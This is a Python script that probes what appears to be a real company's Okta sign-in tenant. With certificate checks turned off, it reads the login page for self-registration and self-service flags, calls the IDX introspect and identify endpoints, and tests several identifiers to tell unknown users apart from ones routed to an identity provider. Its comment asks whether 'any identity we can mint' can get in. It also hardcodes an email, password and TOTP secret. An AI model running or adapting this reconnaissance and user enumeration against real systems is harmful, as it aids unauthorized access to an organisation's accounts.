#!/usr/bin/env python3
# FINAL-2: circlefin org: self-registration? federation? can any identity we can mint get in?
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"; SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(h, p, *a, **k)
jar = {}
def ckh(h): return "; ".join("%s=%s" % kv for kv in jar.get(h, {}).items())
def take(h, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" in f:
            n, val = f.split("=", 1); jar.setdefault(h, {})[n.strip()] = val.strip()
def http(h, m, p, body=None, ct=None, extra=None, limit=400000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(h, 443, timeout=25, context=ctx)
        hd = {"Host": h, "User-Agent": UA, "Accept": "*/*"}
        if jar.get(h): hd["Cookie"] = ckh(h)
        if ct: hd["Content-Type"] = ct
        if extra: hd.update(extra)
        try:
            c.request(m, p, body=body, headers=hd)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(h, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = type(e).__name__; time.sleep(1)
    return None, {"err": last}, b""
def totp(s):
    k = base64.b32decode(s.upper() + "=" * ((8 - len(s) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30), hashlib.sha1).digest(); o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)
st, hd, d = http("circlefin.okta.com", "GET", "/signin/default", extra={"Accept": "text/html"})
html = d.decode("utf-8", "replace")
bag = {}
m = re.search(r"var modelDataBag = '(.+?)';", html, re.S)
if m:
    try: bag = json.loads(m.group(1).encode().decode("unicode_escape"))
    except Exception as e: print("BAG_ERR", e, flush=True)
for k in ["appName", "brandName", "registrationEnabledForSignInWidget", "callSelfServiceEnabled",
          "emailSelfServiceEnabled", "smsSelfServiceEnabled", "selfServiceUnlockEnabled", "passwordlessAuth",
          "interstitialBeforeLoginRedirect", "orgctx", "appProperties", "featureFlags", "useSiwGen3",
          "redirectByFormSubmit", "isMfa"]:
    print("BAG %-38s %s" % (k, json.dumps(bag.get(k), ensure_ascii=False)[:300]), flush=True)
stt = bag.get("stateToken", "")
print("STT_len", len(stt), flush=True)

def rem_names(j):
    out = []
    r = j.get("remediation")
    if isinstance(r, dict):
        for x in (r.get("value") or []):
            if isinstance(x, dict):
                rel = x.get("relatesTo")
                keys = list(rel.keys()) if isinstance(rel, dict) else (rel[0].keys() if isinstance(rel, list) and rel and isinstance(rel[0], dict) else [])
                out.append((x.get("name"), keys, x.get("href")))
    return out

st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                 "application/json", {"Accept": "application/json"})
try: jj = json.loads(d)
except Exception: jj = {}
print("INTROSPECT", st, "rem=", rem_names(jj), flush=True)
print("  user:", json.dumps(jj.get("user", {}))[:400], flush=True)
print("  curAuth:", json.dumps(jj.get("currentAuthenticator", {}))[:250], flush=True)
print("  msgs:", json.dumps((jj.get("messages") or {}).get("value", []))[:400], flush=True)

# identify real vs fake -> distinguishes "user not found" vs "routed to IdP"
for ident in ["zzz-nobody-951137@example.invalid", EMAIL, "someone@circle.com"]:
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                     "application/json", {"Accept": "application/json"})
    try: sh = json.loads(d).get("stateHandle", "")
    except Exception: sh = ""
    if not sh:
        print("IDENT %s -> no stateHandle" % ident, flush=True); continue
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/identify",
                     json.dumps({"stateHandle": sh, "identifier": ident}).encode(), "application/json",
                     {"Accept": "application/json"})
    try: jk = json.loads(d)
    except Exception: jk = {}
    msgs = [x.get("message") for x in ((jk.get("messages") or {}).get("value") or []) if isinstance(x, dict)]
    print("IDENT %-40s -> %s rem=%s msgs=%s" % (ident, st, [r[0] for r in rem_names(jk)], msgs[:3]), flush=True)

# is microvm's app theirs? /app/UserHome without session
for pth in ["/app/UserHome", "/login/default"]:
    st, hd, d = http("circlefin.okta.com", "GET", pth, extra={"Accept": "text/html"})
    t = re.search(r"<title>(.*?)</title>", d.decode("utf-8", "replace"), re.S)
    print("GET %s -> %s loc=%s title=%s" % (pth, st, hd.get("location", "")[:100], (t.group(1).strip()[:60] if t else "")), flush=True)
print("DONE", flush=True)
